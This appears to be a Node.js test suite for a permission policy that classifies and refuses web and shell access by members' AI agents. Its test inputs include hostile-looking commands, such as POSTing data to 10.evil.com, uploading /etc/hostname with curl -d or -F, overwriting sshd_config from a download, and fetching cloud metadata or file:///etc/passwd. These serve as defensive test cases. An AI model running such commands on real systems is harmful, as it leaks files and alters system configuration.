'use strict';
// Members' agents may search and read the web by default (owner's request, 2026-11-28); an admin can still refuse it
// for every member (settings.memberPolicy.web), one member (grants.policy.web) or one agent. Shell downloads (curl, wget,
// httpie, xh) from a machine that is not local are web access too, so a refused web holds for an agent with a shell.
// The web never includes this computer or the home network for a member's agent.
const { test } = require('node:test');
const assert = require('node:assert');
const path = require('path');
// a throwaway install: the settings these rules read come from its own data/, never this install's
const { makeIsolatedInstall } = require('./helpers/isolated-install');
const ISO = makeIsolatedInstall('member-web-');
const P = require(path.join(ISO.lib, 'tool-policy'));

const member = (over = {}) => ({ name: 'kidbot', owner: 'm1', ...over });
const isMemberOwned = (a) => a.owner === 'm1';

function withProviders(providers, fn) {
  P.setMemberProviders(providers);
  try { return fn(); } finally { P.setMemberProviders(null); }
}
const decide = (agent, tool, input, owned = isMemberOwned) => P.decide({ agent, tool, input, isMemberOwned: owned, cwd: '/tmp' });
const bash = (agent, command, owned) => decide(agent, 'Bash', { command }, owned);
const NOT_SET = { memberDefaults: () => ({}), ownerGrants: () => ({}) };
const REFUSED = { memberDefaults: () => ({ web: 'deny' }), ownerGrants: () => ({}) };

test('web is allowed for a member agent when nobody set it; the other member classes stay denied', () => {
  const pol = P.policyFor(member(), { isMemberOwned, ...NOT_SET });
  assert.deepStrictEqual([pol.rules.web, pol.source.web], ['allow', 'role']);
  for (const k of ['read_outside', 'write_outside', 'send', 'admin', 'destroy', 'money']) assert.strictEqual(pol.rules[k], 'deny', k);
});

test('an explicit refusal is kept: install-wide, per member, per agent', () => {
  assert.strictEqual(P.policyFor(member(), { isMemberOwned, ...REFUSED }).rules.web, 'deny');
  assert.strictEqual(P.policyFor(member(), { isMemberOwned, memberDefaults: () => ({}), ownerGrants: () => ({ policy: { web: 'deny' } }) }).rules.web, 'deny');
  assert.strictEqual(P.policyFor(member({ policy: { overrides: { web: 'deny' } } }), { isMemberOwned, ...NOT_SET }).rules.web, 'deny');
  assert.strictEqual(P.policyFor(member(), { isMemberOwned, memberDefaults: () => ({ web: 'ask' }), ownerGrants: () => ({}) }).rules.web, 'ask');
});

test('WebSearch and WebFetch: allowed by default, refused when the owner refuses it', () => {
  withProviders({ ...NOT_SET }, () => {
    assert.deepStrictEqual(['web', 'allow'], [decide(member(), 'WebSearch', { query: 'weather' }).cls, decide(member(), 'WebSearch', { query: 'weather' }).decision]);
    assert.strictEqual(decide(member(), 'WebFetch', { url: 'https://example.org/' }).decision, 'allow');
  });
  withProviders({ ...REFUSED }, () => {
    assert.strictEqual(decide(member(), 'WebSearch', { query: 'weather' }).decision, 'deny');
    assert.strictEqual(decide(member(), 'WebFetch', { url: 'https://example.org/' }).decision, 'deny');
  });
});

test('a member agent never fetches this computer or the home network, even with web allowed', () => {
  withProviders({ memberDefaults: () => ({ web: 'allow' }), ownerGrants: () => ({}) }, () => {
    for (const url of ['http://127.0.0.1:9999/api', 'http://localhost/', 'http://192.168.77.1/', 'http://10.0.0.2/', 'http://172.20.0.1/', 'http://169.254.169.254/latest', 'http://[::1]/']) {
      const d = decide(member(), 'WebFetch', { url });
      assert.deepStrictEqual([d.cls, d.decision], ['web', 'deny'], url);
    }
  });
});

test('shell downloads from the internet are web: refused member refused, allowed member allowed', () => {
  const cmds = ['curl https://example.com', 'curl -sL -o page.html https://example.com/x', 'wget -q https://example.com/f.tar.gz',
    'curl example.com/path', 'http GET https://example.com', 'xh https://example.com'];
  withProviders({ ...REFUSED }, () => {
    for (const c of cmds) assert.deepStrictEqual([bash(member(), c).cls, bash(member(), c).decision], ['web', 'deny'], c);
  });
  withProviders({ ...NOT_SET }, () => {
    for (const c of cmds) assert.deepStrictEqual([bash(member(), c).cls, bash(member(), c).decision], ['web', 'allow'], c);
  });
});

test('local downloads stay reads, and a URL that is only mentioned is not a download', () => {
  withProviders({ ...REFUSED }, () => {
    for (const c of ['curl http://127.0.0.1:8790/health', 'curl -s localhost:9999/api', 'wget http://192.168.250.10/x', 'curl http://10.1.2.3/']) {
      assert.strictEqual(bash(member(), c).cls, 'read', c);
    }
    for (const c of ['grep -r https://example.com notes.txt', 'echo https://example.com', 'python3 -m http.server --help']) {
      assert.notStrictEqual(bash(member(), c).cls, 'web', c);
    }
  });
});

test('lead and worker agents: a download is web, which their roles allow', () => {
  const notMember = () => false;
  for (const agent of [{ name: 'boss', lead: true }, { name: 'helper', category: 'worker' }]) {
    const d = bash(agent, 'curl https://example.com', notMember);
    assert.deepStrictEqual([d.cls, d.decision], ['web', 'allow'], agent.name);
  }
});

test('HTTP writes keep their own classes', () => {
  withProviders({ ...NOT_SET }, () => {
    assert.strictEqual(bash(member(), 'curl -X POST https://example.com/api -d x=1').cls, 'send');
    assert.strictEqual(bash(member(), 'curl -X POST http://127.0.0.1:9999/api -d x=1').cls, 'write_inside');
  });
});

// ── review fixes: a download can't hide a worse class; exact local-host reading; downloader by command position ──
const clsOf = (cmd) => P.classifyCommand(cmd, { cwd: '/tmp', roots: ['/tmp/kid-home'], agentName: 'kidbot' });
const GRANT_WRITE = (extra = {}) => ({ memberDefaults: () => extra, ownerGrants: () => ({ policy: { write_outside: 'allow' } }) });

test('a download does not hide a write or an admin class: the class is the worse, flagged web', () => {
  const a = clsOf('curl -s https://example.com/x > /opt/kid-elsewhere/.profile');
  assert.notStrictEqual(a.cls, 'web');
  assert.strictEqual(a.web, 'example.com');
  const b = clsOf('curl -s https://example.com/x > /etc/ssh/sshd_config');
  assert.strictEqual(b.cls, 'admin');
  assert.strictEqual(b.web, 'example.com');
  withProviders(NOT_SET, () => {
    for (const cmd of ['curl -s https://example.com/x > /opt/kid-elsewhere/.profile', 'curl -s https://example.com/x > /etc/ssh/sshd_config']) {
      const d = bash(member(), cmd);
      assert.strictEqual(d.decision, 'deny', cmd);
      assert.notStrictEqual(d.cls, 'web', cmd);
      assert.strictEqual(d.webAlso, 'example.com', cmd);
    }
  });
  // the flag survives chains and the uncertain readings
  assert.strictEqual(clsOf('echo hi && curl https://example.com/x > /opt/kid-elsewhere/.profile').web, 'example.com');
  assert.strictEqual(clsOf('curl https://example.com/x > /opt/kid-elsewhere/.profile; cat <<EOF\n$(').web, 'example.com');
  const t = P.classifyTool({ tool: 'run_job', input: { command: 'curl https://example.com/x > /opt/kid-elsewhere/.profile' }, agentName: 'kidbot', policy: { roots: ['/tmp/kid-home'] } });
  assert.strictEqual(t.webAlso, 'example.com');
});

test('a download into a write is judged by both rules, the strictest wins', () => {
  for (const out of ['/tmp/out', '/opt/dl/out']) {
    // web refused, write_outside allowed: refused
    const d1 = withProviders({ memberDefaults: () => ({ web: 'deny' }), ownerGrants: () => ({ policy: { write_outside: 'allow' } }) }, () => bash(member(), `curl https://example.com/x > ${out}`));
    assert.strictEqual(d1.decision, 'deny', out);
    // web allowed, write_outside allowed: allowed
    const d2 = withProviders(GRANT_WRITE(), () => bash(member(), `curl https://example.com/x > ${out}`));
    assert.strictEqual(d2.decision, 'allow', out);
  }
  // web allowed, write_outside not granted: refused where the write lands outside the member's folders
  const d3 = withProviders(NOT_SET, () => bash(member(), 'curl https://example.com/x > /opt/dl/out'));
  assert.strictEqual(d3.decision, 'deny');
  assert.strictEqual(d3.cls, 'write_outside');
  assert.strictEqual(d3.webAlso, 'example.com');
  // web asks, write_outside allowed: asks, under its own approval key (review round 4: an approval of the write alone
  // must not answer for the download)
  const d4 = withProviders({ memberDefaults: () => ({ web: 'ask' }), ownerGrants: () => ({ policy: { write_outside: 'allow' } }) }, () => bash(member(), 'curl https://example.com/x > /opt/dl/out'));
  assert.strictEqual(d4.decision, 'ask');
  assert.strictEqual(d4.allowKey, JSON.stringify(['kidbot|write_outside', ['web'], 'example.com']));
});

test('only an exact local name or private address is local: lookalike names are web', () => {
  for (const u of ['https://10.example.org/x', 'https://127.attacker.example.com/x', 'https://hubhost.example.com/x']) {
    assert.strictEqual(clsOf(`curl ${u}`).cls, 'web', u);
  }
  assert.strictEqual(clsOf('curl -X POST https://10.evil.com -d @x').cls, 'send');
  assert.strictEqual(clsOf('curl -X POST http://192.168.77.5/api -d @x').cls, 'write_inside');
});

test('the downloader is found by command position; options and their values are not hosts', () => {
  // a program named by its path is also a read of that path (outside the folders for /usr/bin); the download is still flagged
  assert.strictEqual(clsOf('/usr/bin/curl https://example.com/x').web, 'example.com');
  for (const cmd of ['https example.com', 'curl -O example.com/f.tar', 'wget -d example.com', 'curl --url=example.com', 'curl --url example.com', 'curl "$U"', 'curl -sSo out.html https://example.com/x', 'http GET example.com name=value']) {
    assert.strictEqual(P.classifyCommand(cmd, { cwd: '/tmp/kid-home', roots: ['/tmp/kid-home'], agentName: 'kidbot' }).cls, 'web', cmd);
  }
  // saved in a working folder outside the agent's folders it is a write there, and still web access
  for (const cmd of ['curl -O example.com/f.tar', 'curl -sSo out.html https://example.com/x']) {
    assert.deepStrictEqual([clsOf(cmd).cls, clsOf(cmd).web], ['write_outside', 'example.com'], cmd);
  }
  for (const cmd of ['grep -n http package.json', 'grep -rn curl README.md', 'echo wget install.sh', 'git log -S curl -- app.js',
    'curl -sSo out.html http://127.0.0.1:8790/x', 'curl -b cookies.txt http://127.0.0.1:8790/api', 'curl http://nas/share', 'curl http://printer.local/', 'curl -H "Referer: https://example.com" http://127.0.0.1:8790/x']) {
    assert.notStrictEqual(clsOf(cmd).cls, 'web', cmd);
    assert.ok(!clsOf(cmd).web, cmd);
  }
});

test('member WebFetch: addresses that are not a public http(s) URL are refused', () => {
  withProviders(NOT_SET, () => {
    for (const url of ['http://[::ffff:127.0.0.1]/', 'http://[::ffff:169.254.169.254]/', 'http://[::]/', 'http://[fea0::1]/', 'http://localhost./', 'http://foo.localhost/', 'http://nas/', '127.0.0.1:8790/api', 'file:///etc/passwd', '', 'not a url']) {
      assert.strictEqual(decide(member(), 'WebFetch', { url }).decision, 'deny', url);
    }
    assert.strictEqual(decide(member(), 'WebFetch', { url: 'https://example.org/' }).decision, 'allow');
    assert.strictEqual(decide(member(), 'WebSearch', { query: 'x' }).decision, 'allow');
  });
});

test('a download that reads a file outside the folders keeps read_outside, and both rules apply (review round 2)', () => {
  withProviders({ ...NOT_SET }, () => {
    // curl -K /etc/curlrc reads more options from a file: since the embedded-program sweep that is admin (computed-program), still refused
    const k = bash(member(), 'curl -K /etc/curlrc https://example.com');
    assert.deepStrictEqual([k.cls, k.decision], ['admin', 'deny']);
    for (const c of ['curl -H @/etc/hostname https://example.com', 'curl -d @/etc/hostname https://example.com/form', "curl -F 'f=@/etc/hostname;type=text/plain' https://example.com/up"]) {
      const d = bash(member(), c);
      assert.ok(['read_outside', 'send'].includes(d.cls), `${c}: ${d.cls}`);   // a body (-d, -F) makes it a send, which is worse
      assert.deepStrictEqual([d.webAlso, d.decision], ['example.com', 'deny'], c);
    }
  });
});

test('a grant for one class never opens another the command also needs (review round 3)', () => {
  withProviders({ memberDefaults: () => ({}), ownerGrants: () => ({ policy: { send: 'allow' } }) }, () => {
    const d = bash(member(), 'curl -d @/etc/hostname https://example.com/form');
    assert.deepStrictEqual([d.cls, d.alsoClasses, d.decision], ['send', ['read_outside'], 'deny']);
    assert.match(d.reason, /send = allow .*read_outside: deny/);
    assert.strictEqual(bash(member(), 'curl -d @/tmp/kid-home/notes.txt https://example.com/form').decision, 'allow');
  });
  withProviders({ memberDefaults: () => ({ read_outside: 'allow' }), ownerGrants: () => ({ policy: { send: 'allow' } }) }, () => {
    assert.strictEqual(bash(member(), 'curl -d @/etc/hostname https://example.com/form').decision, 'allow');
  });
});

test("wiring: a member's agent without the hub's hands fetches pages with the hub's WebFetch, not the client's own (review round 3)", () => {
  const src = require('fs').readFileSync(require('path').join(__dirname, '..', 'lib', 'sdk-chat.js'), 'utf8');
  // isolated agents (lib/isolation) add: `(memberOwned || keptTurn)` and a longer block (the kept agent's WebSearch is the hub's too)
  const m = src.match(/if \(\(memberOwned \|\| keptTurn\) && !scopedWorker && \(!hubHands \|\| sandboxWithheld\)\) \{([\s\S]{0,1200}?)\n    \}/);
  assert.ok(m, 'the member block is there');
  assert.match(m[1], /extraHands\.push\('WebFetch'\)/);
  assert.match(m[1], /disallowedTools = \[\.\.\.new Set\(\[\.\.\.\(queryOptions\.disallowedTools \|\| \[\]\), 'WebFetch'\]\)\]/);
  // a boxed agent whose box is withheld has no client built-ins: it searches with the hub's WebSearch, unless the client's own was kept (member-web-2)
  assert.match(m[1], /if \(sandboxWithheld && !clientSearch && !extraHands\.includes\('WebSearch'\)\) extraHands\.push\('WebSearch'\);/);
  assert.ok(src.indexOf("if ((memberOwned || keptTurn) && !scopedWorker && (!hubHands || sandboxWithheld))") < src.indexOf('withSearchBoth(queryOptions, extraHands.length > 0'), 'set before the hub tools are added');
  // review round 4: a worker without tools and a check agent keep exactly their tool scope
  assert.match(src, /const scopedWorker = !!\(twVirtual && \(twVirtual\.toolScope === 'none' \|\| twVirtual\.selfCheck === true\)\);/);
});

test('an approval of the main class alone never answers for a class the command also needs (review round 4)', () => {
  withProviders({ memberDefaults: () => ({}), ownerGrants: () => ({ policy: { send: 'ask', read_outside: 'ask' } }) }, () => {
    const agent = member();
    const plain = P.decide({ agent, tool: 'Bash', input: { command: 'curl -d @/tmp/kid-home/notes.txt https://example.com/form' }, isMemberOwned, cwd: '/tmp' });
    assert.strictEqual(plain.decision, 'ask');
    const allowances = new Set([plain.allowKey]);   // the person approved that send for a while
    const again = P.decide({ agent, tool: 'Bash', input: { command: 'curl -d @/tmp/kid-home/notes.txt https://example.com/form' }, isMemberOwned, cwd: '/tmp', allowances });
    assert.strictEqual(again.decision, 'allow', 'the same kind of call is covered by its own approval');
    const outside = P.decide({ agent, tool: 'Bash', input: { command: 'curl -d @/etc/hostname https://example.com/form' }, isMemberOwned, cwd: '/tmp', allowances });
    assert.strictEqual(outside.decision, 'ask', 'a send that also reads outside the folders needs its own approval');
    assert.notStrictEqual(outside.allowKey, plain.allowKey);
  });
});

test("the owner's 'every agent' private-address choice lets members reach home pages, never malformed URLs (review round 5)", () => {
  const settings = require(path.join(ISO.lib, 'settings'));
  const real = settings.getSetting;
  settings.getSetting = (k, d) => (k === 'webFetch' ? { allowPrivate: 'all' } : real.call(settings, k, d));
  try {
    withProviders(NOT_SET, () => {
      assert.strictEqual(decide(member(), 'WebFetch', { url: 'http://192.168.77.1/' }).decision, 'allow');
      for (const url of ['not a url', '127.0.0.1:8790/api', 'file:///etc/passwd']) assert.strictEqual(decide(member(), 'WebFetch', { url }).decision, 'deny', url);
    });
  } finally { settings.getSetting = real; }
  withProviders(NOT_SET, () => assert.strictEqual(decide(member(), 'WebFetch', { url: 'http://192.168.77.1/' }).decision, 'deny', 'without that choice it stays refused'));
});

// member-web-2: a boxed member's agent on the Claude client keeps the client's own WebSearch (no search key needed); WebFetch stays the
// hub's; a refused member's agent never gets it.
test("member-web-2: a boxed client's allow-list holds WebSearch only when asked, and only for a boxed client", () => {
  const ci = require('../lib/client-isolation');
  assert.deepStrictEqual(ci.isolationFor({ boxed: true }).tools, ['ToolSearch']);
  assert.deepStrictEqual(ci.isolationFor({ boxed: true, clientWebSearch: true }).tools, ['ToolSearch', 'WebSearch']);
  assert.strictEqual(ci.isolationFor({ boxed: false, clientWebSearch: true }).tools, undefined, 'a host client keeps its normal built-ins');
  assert.ok(!ci.isolationFor({ boxed: true, clientWebSearch: true }).tools.includes('WebFetch'), 'never the client WebFetch');
});

test("member-web-2 wiring: the client's WebSearch is kept for a boxed member's agent whose web is allowed, and the hub's WebSearch is left out", () => {
  const src = require('fs').readFileSync(require('path').join(__dirname, '..', 'lib', 'sdk-chat.js'), 'utf8');
  // isolated agents (lib/isolation) add: `!isIsolatedTurn(agentName)` (a kept agent's search is the hub's)
  assert.match(src, /const clientSearch = !!\(memberOwned && !isIsolatedTurn\(agentName\) && !scopedWorker && \(hands\.sandboxed \|\| sandboxWithheld\) && !blockedTools\.includes\('WebSearch'\) && !memberWebRefused\(agentName\)\);/);
  // review r1 (GPT-6): boxed only; hubHands alone (the hub's tools without a box) keeps the hub's search
  assert.ok(!/const clientSearch = [^\n]*hubHands/.test(src), 'not keyed on hubHands');
  assert.match(src, /if \(clientSearch\) \{\n      queryOptions\.disallowedTools = \(queryOptions\.disallowedTools \|\| \[\]\)\.filter\(\(t\) => t !== 'WebSearch'\);\n      queryOptions\.allowedTools = \[\.\.\.new Set\(\[\.\.\.\(queryOptions\.allowedTools \|\| \[\]\), 'WebSearch'\]\)\];/);
  assert.match(src, /buildHandsMcpServer\(sdk, hands\.tools, \{ blocked: clientSearch \? \[\.\.\.blockedTools, 'WebSearch'\] : blockedTools,/);
  assert.match(src, /clientIsolation\.isolationFor\(\{ boxed: !!hands\.sandboxed, [^\n]*clientWebSearch: clientSearch \}\)/);
  // decided before the hub's tools are built
  assert.ok(src.indexOf('const clientSearch = ') < src.indexOf('queryOptions.mcpServers.hub = buildHandsMcpServer('));
  // refused (or unknown) web: no client search
  // (tw-web-tidy: the decision moved into memberWebRefusedIn, which also judges a temporary worker by its parent; behaviour in test/member-web-tw.test.js)
  const fn = src.match(/function memberWebRefusedIn\(agentName, all[^\n]*\{[\s\S]*?\n\}/);
  assert.ok(fn, 'memberWebRefusedIn is there');
  assert.match(fn[0], /return !\(p && p\.rules && \(p\.rules\.web === 'allow' \|\| p\.rules\.web === 'ask'\)\);/);
  assert.match(fn[0], /\} catch \{ return true; \}/);
  assert.match(fn[0], /if \(!parent\) return true;/);
  assert.match(src, /function memberWebRefused\(agentName\) \{\n  try \{\n    return memberWebRefusedIn\([\s\S]*?\n  \} catch \{ return true; \}\n\}/);
});
